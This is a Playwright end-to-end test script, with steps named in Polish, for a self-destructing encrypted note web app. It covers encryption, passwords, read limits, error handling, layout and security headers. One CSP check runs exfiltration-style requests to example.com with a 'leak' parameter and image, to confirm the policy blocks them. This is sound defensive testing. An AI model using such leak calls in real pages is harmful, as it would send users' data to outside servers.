/*
 * End-to-end GUI test for the Playwright MCP tool `browser_run_code_unsafe` (not a @playwright/test spec).
 * Run from Claude Code with the Playwright plugin:
 *   1. cd web && npm run build            (the Go binary embeds web/build)
 *   2. go run .                           (local mode: mock DB + mock KMS on :3000)
 *   3. browser_run_code_unsafe with filename "web/tests/e2e.js"
 * Returns a PASS/FAIL report. Each read opens a fresh page, because navigating to a URL
 * that differs only by its #hash does not reload the app.
 */
async (page) => {
  const BASE = 'http://localhost:3000/';
  const ctx = page.context();
  const results = [];
  const consoleErrors = [];
  const ok = (name, pass, info = '') => results.push(`${pass ? 'PASS' : 'FAIL'} | ${name}${info ? ' | ' + info : ''}`);
  const v = await (await ctx.request.get(BASE + 'variables', { headers: { 'Accept-Language': 'pl' } })).json();

  async function fresh() {
    const p = await ctx.newPage();
    p.alerts = [];
    p.on('dialog', async d => { p.alerts.push(d.message()); await d.accept(); });
    p.on('console', m => { if (m.type() === 'error') consoleErrors.push(m.text().split('\n')[0]); });
    p.on('pageerror', e => consoleErrors.push('PAGEERROR: ' + e.message));
    return p;
  }
  const localize = link => link.replace(/^https?:\/\/[^/]+\//, BASE);
  async function encrypt(msg, password) {
    const p = await fresh();
    await p.goto(BASE);
    await p.locator('textarea').first().fill(msg);
    if (password) { await p.locator('button.btn-success').click(); await p.locator('input[placeholder]').fill(password); }
    await p.locator('button.btn-danger').click();
    await p.locator('#link').waitFor({ timeout: 30000 });
    return { p, link: localize(await p.locator('#link').inputValue()) };
  }
  async function openLink(link) {
    const p = await fresh();
    await p.goto(link);
    await p.locator('button.btn-danger').waitFor();
    return p;
  }
  const shown = async p => { await p.locator('.br-line').waitFor({ timeout: 30000 }); return p.locator('.br-line').textContent(); };
  const readInfo = async p => { await p.getByText(v.messageRead).waitFor({ timeout: 10000 }).catch(() => {}); return p.getByText(v.messageRead).isVisible(); };
  const newBtn = p => p.getByRole('button', { name: v.newMessageButton });

  // 1. empty message
  { const p = await fresh(); await p.goto(BASE);
    await p.locator('button.btn-danger').click(); await p.waitForTimeout(400);
    ok('Pusta wiadomość -> walidacja', await p.locator('textarea.is-invalid').count() === 1 && await p.locator('#link').count() === 0);
    await p.close(); }

  // 2-3. no password round trip
  const msg1 = 'Test bez hasła — zażółć gęślą jaźń 🔐\nlinia 2';
  const { p: e1, link: link1 } = await encrypt(msg1);
  ok('Szyfrowanie bez hasła -> link', link1.includes('#'));
  ok('Przycisk kopiowania obecny', await e1.locator('button.btn-warning').count() === 1);
  await newBtn(e1).click();
  ok('"Nowa wiadomość" z ekranu linku -> formularz', await e1.locator('#link').count() === 0 && await e1.locator('textarea').count() === 1);
  await e1.close();
  { const p = await openLink(link1);
    ok('Link bez hasła: brak pola hasła', await p.locator('input[placeholder]').count() === 0);
    await p.locator('button.btn-danger').click();
    const got = await shown(p);
    ok('Odczyt bez hasła: treść zgodna', got === msg1);
    await newBtn(p).click();
    ok('"Nowa wiadomość" z ekranu treści -> formularz', await p.locator('textarea').count() === 1);
    await p.close(); }

  // 4. second read -> messageRead + button
  { const p = await openLink(link1);
    await p.locator('button.btn-danger').click();
    const info = await readInfo(p);
    ok('Ponowny odczyt -> napis messageRead, bez alertu', info && p.alerts.length === 0, JSON.stringify(p.alerts));
    ok('Ponowny odczyt -> przycisk odczytu ukryty', await p.locator('button.btn-danger').count() === 0);
    await newBtn(p).click();
    ok('"Nowa wiadomość" z ekranu messageRead -> formularz', await p.locator('textarea').count() === 1);
    await p.locator('textarea').fill('z messageRead');
    await p.locator('button.btn-danger').click();
    await p.locator('#link').waitFor({ timeout: 30000 });
    const l = localize(await p.locator('#link').inputValue());
    await p.close();
    const r = await openLink(l); await r.locator('button.btn-danger').click();
    ok('Nowa wiadomość po messageRead da się odczytać', await shown(r) === 'z messageRead');
    await r.close(); }

  // 5. password UI
  { const p = await fresh(); await p.goto(BASE);
    await p.locator('textarea').first().fill('x');
    await p.locator('button.btn-success').click();
    await p.locator('button.btn-danger').click(); await p.waitForTimeout(400);
    ok('Hasło włączone, puste -> walidacja', await p.locator('input[placeholder].is-invalid').count() === 1);
    await p.locator('input[placeholder]').fill('a');
    ok('Wpisanie hasła usuwa błąd walidacji', await p.locator('input[placeholder].is-invalid').count() === 0);
    await p.locator('input[placeholder] + button').click();
    ok('Pokaż/ukryj hasło', await p.locator('input[placeholder]').getAttribute('type') === 'text');
    await p.locator('button.btn-success').click();
    ok('Ponowny klik "Hasło" chowa pole', !(await p.locator('input[placeholder]').isVisible()));
    await p.close(); }

  // 6. password round trip
  const msg2 = 'Tajne z hasłem 123', pass = 'Kor3ktne-Haslo!';
  const { p: e2, link: link2 } = await encrypt(msg2, pass); await e2.close();
  { const p = await openLink(link2);
    ok('Link z hasłem: pole hasła widoczne', await p.locator('input[placeholder]').count() === 1);
    await p.locator('button.btn-danger').click(); await p.waitForTimeout(1500);
    ok('Puste hasło przy odczycie -> walidacja', await p.locator('input.is-invalid').count() === 1);
    await p.locator('input[placeholder]').fill('zle-haslo');
    await p.locator('button.btn-danger').click();
    await p.locator('button.btn-danger:not(.disabled)').waitFor({ timeout: 30000 }); await p.waitForTimeout(300);
    ok('Błędne hasło -> walidacja, brak treści', await p.locator('input.is-invalid').count() === 1 && await p.locator('.br-line').count() === 0);
    await p.locator('input[placeholder]').fill(pass);
    await p.locator('button.btn-danger').click();
    ok('Poprawne hasło -> treść zgodna', await shown(p) === msg2);
    await p.waitForTimeout(1500); await p.close(); }
  { const p = await openLink(link2);
    await p.locator('input[placeholder]').fill(pass);
    await p.locator('button.btn-danger').click();
    ok('Wiadomość z hasłem usunięta -> messageRead', await readInfo(p) && p.alerts.length === 0 && await p.locator('input[placeholder]').count() === 0);
    await p.close(); }

  // 7. read limit
  { const { p: e, link } = await encrypt('limit', 'Limit-Haslo-99'); await e.close();
    let loads = 0;
    for (let i = 1; i <= 11; i++) {
      const p = await openLink(link);
      await p.locator('input[placeholder]').fill('zle');
      await p.locator('button.btn-danger').click();
      await Promise.race([
        p.locator('input.is-invalid').waitFor({ timeout: 30000 }),
        p.getByText(v.messageRead).waitFor({ timeout: 30000 }),
      ]);
      if (await p.locator('input.is-invalid').count() === 1) loads++;
      await p.close();
    }
    const p = await openLink(link);
    await p.locator('input[placeholder]').fill('Limit-Haslo-99');
    await p.locator('button.btn-danger').click();
    ok('Limit 10 odczytów z hasłem -> potem messageRead', loads === 10 && await readInfo(p), `udane pobrania: ${loads}`);
    await p.close(); }

  // 8. corrupted link
  { const p = await fresh(); await p.goto(BASE + '#@@@nie-base64@@@');
    await p.locator('button.btn-danger').click(); await p.waitForTimeout(800);
    ok('Uszkodzony link -> alert', p.alerts.includes(v.linkIsCorrupted), JSON.stringify(p.alerts));
    await p.close(); }

  // 9. network errors
  { const p = await fresh(); await p.route('**/save', r => r.abort()); await p.goto(BASE);
    await p.locator('textarea').first().fill('net'); await p.locator('button.btn-danger').click(); await p.waitForTimeout(1500);
    ok('Błąd sieci przy zapisie -> alert, przycisk aktywny', p.alerts.includes(v.encryptNetworkError) && await p.locator('button.btn-danger.disabled').count() === 0);
    await p.close(); }
  { const { p: e, link } = await encrypt('read net err'); await e.close();
    const p = await fresh(); await p.route('**/read', r => r.abort()); await p.goto(link);
    await p.locator('button.btn-danger').click(); await p.waitForTimeout(1500);
    ok('Błąd sieci przy odczycie -> alert, bez messageRead', p.alerts.includes(v.decryptNetworkError) && !(await p.getByText(v.messageRead).isVisible()));
    await p.close();
    const p2 = await openLink(link); await p2.locator('button.btn-danger').click();
    ok('Po błędzie sieci wiadomość nadal czytelna', await shown(p2) === 'read net err');
    await p2.close(); }
  { const p = await fresh(); await p.route('**/variables', r => r.abort()); await p.goto(BASE); await p.waitForTimeout(1500);
    ok('Błąd /variables -> alert, strona się renderuje', p.alerts.length === 1 && await p.locator('textarea').count() === 1);
    ok('Błąd /variables -> domyślny tytuł i lang', await p.title() !== '' && await p.locator('html').getAttribute('lang') === 'en');
    await p.close(); }

  // 10. long message
  { const long = 'A'.repeat(100000);
    const { p: e, link } = await encrypt(long); await e.close();
    const p = await openLink(link); await p.locator('button.btn-danger').click();
    ok('Długa wiadomość (100k znaków)', (await shown(p)) === long);
    await p.close(); }

  // 11. English locale
  { const c = await ctx.browser().newContext({ locale: 'en-US' });
    const p = await c.newPage(); await p.goto(BASE);
    const btn = await p.locator('button.btn-danger').innerText();
    ok('Wersja angielska', /[A-Za-z]/.test(btn) && btn !== v.secureButton, btn.trim());
    await c.close(); }

  // 12. page title and lang follow the served language
  for (const [header, lang] of [['en-US', 'en'], ['pl-PL', 'pl'], ['zh-TW', 'zh-Hant'], ['zh-CN', 'zh-Hans'], ['nn-NO', 'nb']]) {
    const c = await ctx.browser().newContext({ extraHTTPHeaders: { 'Accept-Language': header } });
    const expected = await (await c.request.get(BASE + 'variables')).json();
    const p = await c.newPage(); await p.goto(BASE); await p.locator('textarea').first().waitFor();
    const title = await p.title(), htmlLang = await p.locator('html').getAttribute('lang');
    ok(`Tytuł i lang dla ${header}`, title === expected.title && htmlLang === lang, `${htmlLang} | ${title}`);
    await c.close();
  }

  // 13. password row: above the field on narrow screens, in one row from 390 px
  { const { p: e, link } = await encrypt('narrow', pass); await e.close();
    const c = await ctx.browser().newContext({ viewport: { width: 360, height: 640 }, extraHTTPHeaders: { 'Accept-Language': 'el' } });
    const p = await c.newPage(); await p.goto(BASE);
    await p.locator('textarea').first().waitFor();
    await p.locator('button.btn-success').click();
    const label = p.locator('label[for=password]'), input = p.locator('#password');
    ok('Wąski ekran: etykieta nad polem', await label.isVisible() && (await label.boundingBox()).y < (await input.boundingBox()).y);
    await label.click();
    ok('Wąski ekran: etykieta ustawia fokus', await input.evaluate(e => e === document.activeElement));
    ok('Wąski ekran: oko w wierszu pola', Math.abs((await p.locator('#password + button').boundingBox()).y - (await input.boundingBox()).y) < 2);
    ok('Wąski ekran: pole szerokie i zaokrąglone', (await input.boundingBox()).width > 200 && await input.evaluate(e => getComputedStyle(e).borderTopLeftRadius) !== '0px');
    ok('Wąski ekran: placeholder ukryty', await input.evaluate(e => getComputedStyle(e, '::placeholder').color) === 'rgba(0, 0, 0, 0)');
    ok('Wąski ekran: brak przewijania w bok', await p.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth));
    await p.setViewportSize({ width: 390, height: 640 });
    ok('Od 390 px: etykieta w wierszu pola', !(await label.isVisible()) && await p.locator('.input-group-text').first().isVisible());
    ok('Od 390 px: placeholder ukryty, brak przewijania w bok', await input.evaluate(e => getComputedStyle(e, '::placeholder').color) === 'rgba(0, 0, 0, 0)' &&
      await p.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth));
    await p.close();
    const r = await c.newPage(); await r.goto(link); await r.locator('button.btn-danger').waitFor();
    ok('Wąski ekran: etykieta przy odczycie', await r.locator('label[for=password]').isVisible() && !(await r.locator('.input-group-text').first().isVisible()));
    await c.close(); }

  // 14. action buttons: stacked below 768 px, so long texts stay in one line
  { const c = await ctx.browser().newContext({ viewport: { width: 576, height: 640 }, extraHTTPHeaders: { 'Accept-Language': 'ru' } });
    const p = await c.newPage(); await p.goto(BASE);
    const toggle = p.locator('button.btn-success'), secure = p.locator('button.btn-danger');
    await secure.waitFor();
    const stacked = async () => (await toggle.boundingBox()).y < (await secure.boundingBox()).y;
    ok('Przyciski przy 576 px: jeden pod drugim, w jednym wierszu', await stacked() && (await secure.boundingBox()).height === (await toggle.boundingBox()).height);
    await p.setViewportSize({ width: 768, height: 640 });
    ok('Przyciski od 768 px: obok siebie', !(await stacked()));
    await c.close(); }

  // 15. slow scrypt: the page keeps redrawing, the form is locked and a second click does nothing
  { const slow = async p => { const cdp = await ctx.newCDPSession(p); await cdp.send('Emulation.setCPUThrottlingRate', { rate: 20 }); };
    // clicks the red button twice and watches the frames until the selector appears
    const watch = (p, selector) => p.evaluate(selector => new Promise(done => {
      const button = /** @type {HTMLButtonElement} */ (document.querySelector('button.btn-danger')), start = performance.now();
      let last = start, longest = 0, frames = 0, state = null;
      const frame = () => {
        const now = performance.now();
        longest = Math.max(longest, now - last); last = now;
        if (++frames === 3) {
          const spinner = document.querySelector('.spinner-border');
          state = { spinner: !!spinner && getComputedStyle(spinner).display !== 'none', open: [...document.querySelectorAll('textarea, #password, button.btn-danger, button.btn-success')].filter(e => !e.matches(':disabled')).length };
          button.click();
        }
        if (document.querySelector(selector)) done({ total: now - start, longest, ...state });
        else requestAnimationFrame(frame);
      };
      button.click();
      requestAnimationFrame(frame);
    }), selector);
    const report = r => `razem ${Math.round(r.total)} ms, najdłuższa przerwa ${Math.round(r.longest)} ms`;
    const p = await fresh(); let saves = 0; p.on('request', r => { if (r.url().endsWith('/save')) saves++; });
    await p.goto(BASE); await p.locator('textarea').first().fill('wolny telefon');
    await p.locator('button.btn-success').click(); await p.locator('#password').fill(pass);
    await slow(p);
    const e = await watch(p, '#link');
    ok('Wolne szyfrowanie: strona się odświeża', e.longest < e.total / 3, report(e));
    ok('Wolne szyfrowanie: kółko widoczne, formularz zablokowany', e.spinner && e.open === 0);
    ok('Wolne szyfrowanie: drugie kliknięcie bez skutku', saves === 1, `zapisy: ${saves}`);
    const link = localize(await p.locator('#link').inputValue()); await p.close();
    const q = await openLink(link); let reads = 0; q.on('request', r => { if (r.url().endsWith('/read')) reads++; });
    await q.locator('#password').fill(pass); await slow(q);
    const d = await watch(q, '.br-line');
    ok('Wolny odczyt: strona się odświeża', d.longest < d.total / 3, report(d));
    ok('Wolny odczyt: kółko widoczne, formularz zablokowany', d.spinner && d.open === 0);
    ok('Wolny odczyt: treść zgodna, jedno pobranie', await shown(q) === 'wolny telefon' && reads === 1, `pobrania: ${reads}`);
    await newBtn(q).click();
    ok('Nowa wiadomość po odczycie z hasłem: hasło przeniesione', await q.locator('#password').isVisible() && await q.locator('#password').inputValue() === pass);
    await q.close();

    // leaving the screen during the calculation must not bring the message back or delete it
    const { p: e3, link: link3 } = await encrypt('przerwany odczyt', pass); await e3.close();
    const s = await openLink(link3); let deletes = 0; s.on('request', r => { if (r.method() === 'DELETE') deletes++; });
    await s.locator('#password').fill(pass); await slow(s);
    const loaded = s.waitForResponse(r => r.url().endsWith('/read'));
    await s.locator('button.btn-danger').click(); await loaded;
    await newBtn(s).click(); const left = await s.locator('textarea').count() === 1 && await s.locator('.br-line').count() === 0;
    await s.waitForTimeout(4500);
    ok('Wyjście w trakcie liczenia: formularz zostaje, bez usuwania', left && await s.locator('textarea').count() === 1 && await s.locator('.br-line').count() === 0 && deletes === 0, `usunięcia: ${deletes}`);
    await s.close();
    const again = await openLink(link3); await again.locator('#password').fill(pass); await again.locator('button.btn-danger').click();
    ok('Wyjście w trakcie liczenia: notatkę nadal da się odczytać', await shown(again) === 'przerwany odczyt');
    await again.close(); }

  // 16. copy button (the copy event is cancelled, so the system clipboard stays untouched)
  { const { p, link } = await encrypt('kopiowanie');
    await p.evaluate(() => document.addEventListener('copy', e => {
      const t = /** @type {HTMLTextAreaElement} */ (e.target);
      document.body.dataset.copied = t.value.substring(t.selectionStart, t.selectionEnd);
      e.preventDefault();
    }, true));
    await p.locator('button.btn-warning').click();
    ok('Przycisk kopiuje cały link', localize(await p.evaluate(() => document.body.dataset.copied || '')) === link);
    await p.close(); }

  // 17. security headers and Content Security Policy
  { const headers = (await ctx.request.get(BASE)).headers();
    const csp = headers['content-security-policy'] || '';
    ok('Nagłówki bezpieczeństwa', headers['x-content-type-options'] === 'nosniff' && headers['x-frame-options'] === 'DENY' &&
      headers['referrer-policy'] === 'no-referrer' && !!headers['strict-transport-security']);
    ok('CSP w nagłówku', csp.includes("connect-src 'self'") && csp.includes("img-src 'self' data:") && csp.includes("base-uri 'none'") && csp.includes("frame-ancestors 'none'"), csp.slice(0, 60));
    ok('Brak naruszeń CSP podczas testów', !consoleErrors.some(e => /Content.Security.Policy/i.test(e)), consoleErrors.find(e => /Content.Security.Policy/i.test(e)));
    const p = await fresh(); await p.goto(BASE); await p.locator('textarea').first().waitFor();
    const inline = await p.evaluate(() => { const s = document.createElement('script'); s.textContent = 'document.body.dataset.inline = "1"'; document.head.append(s); return document.body.dataset.inline; });
    ok('CSP: skrypt inline działa (Cloudflare, SvelteKit)', inline === '1');
    await p.close();
    const q = await fresh(); await q.goto(BASE); await q.locator('textarea').first().waitFor();
    const blocked = await q.evaluate(() => new Promise(done => {
      const seen = [];
      document.addEventListener('securitypolicyviolation', e => seen.push(e.effectiveDirective));
      fetch('https://example.com/?leak=1', { mode: 'no-cors' }).catch(() => {});
      new Image().src = 'https://example.com/leak.png';
      setTimeout(() => done(seen), 500);
    }));
    ok('CSP blokuje wysyłanie danych na obcy serwer', blocked.includes('connect-src') && blocked.includes('img-src'), blocked.join(','));
    await q.close(); }

  const failed = results.filter(r => r.startsWith('FAIL')).length;
  return `${results.length - failed}/${results.length} PASS\n` + results.join('\n') +
    '\n\nBłędy konsoli:\n' + ([...new Set(consoleErrors)].join('\n') || '(brak)');
}
